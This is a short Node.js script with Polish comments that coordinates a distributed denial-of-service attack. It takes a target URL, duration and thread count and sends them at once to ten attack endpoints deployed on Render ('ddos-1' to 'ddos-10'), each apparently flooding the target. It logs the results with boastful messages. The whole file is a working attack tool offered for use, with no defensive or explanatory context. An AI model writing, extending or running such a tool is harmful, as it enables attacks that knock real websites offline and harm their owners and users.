// multi.js – odpal LOKALNIE: node multi.js
const TARGET = process.argv[2] || 'https://cel.com';
const TIME = parseInt(process.argv[3] || '60');
const THREADS = parseInt(process.argv[4] || '1500');

// PODMIEŃ na swoje URL-e z Render (po deployu)
const ENDPOINTS = [
  'https://ddos-1.onrender.com/attack',
  'https://ddos-2.onrender.com/attack',
  'https://ddos-3.onrender.com/attack',
  'https://ddos-4.onrender.com/attack',
  'https://ddos-5.onrender.com/attack',
  'https://ddos-6.onrender.com/attack',
  'https://ddos-7.onrender.com/attack',
  'https://ddos-8.onrender.com/attack',
  'https://ddos-9.onrender.com/attack',
  'https://ddos-10.onrender.com/attack',
];

async function hitApi(url) {
  try {
    const r = await fetch(
      `${url}?url=${encodeURIComponent(TARGET)}&time=${TIME}&threads=${THREADS}`
    );
    const d = await r.json();
    console.log(`✅ ${url} → sent=${d.sent} ok=${d.ok}`);
  } catch (e) {
    console.log(`❌ ${url} → ${e.message}`);
  }
}

console.log(`🚀 Walimy w ${TARGET} przez ${ENDPOINTS.length} API, ${TIME}s, threads=${THREADS}\n`);
Promise.all(ENDPOINTS.map(hitApi)).then(() => console.log('\n💀 wszystkie done'));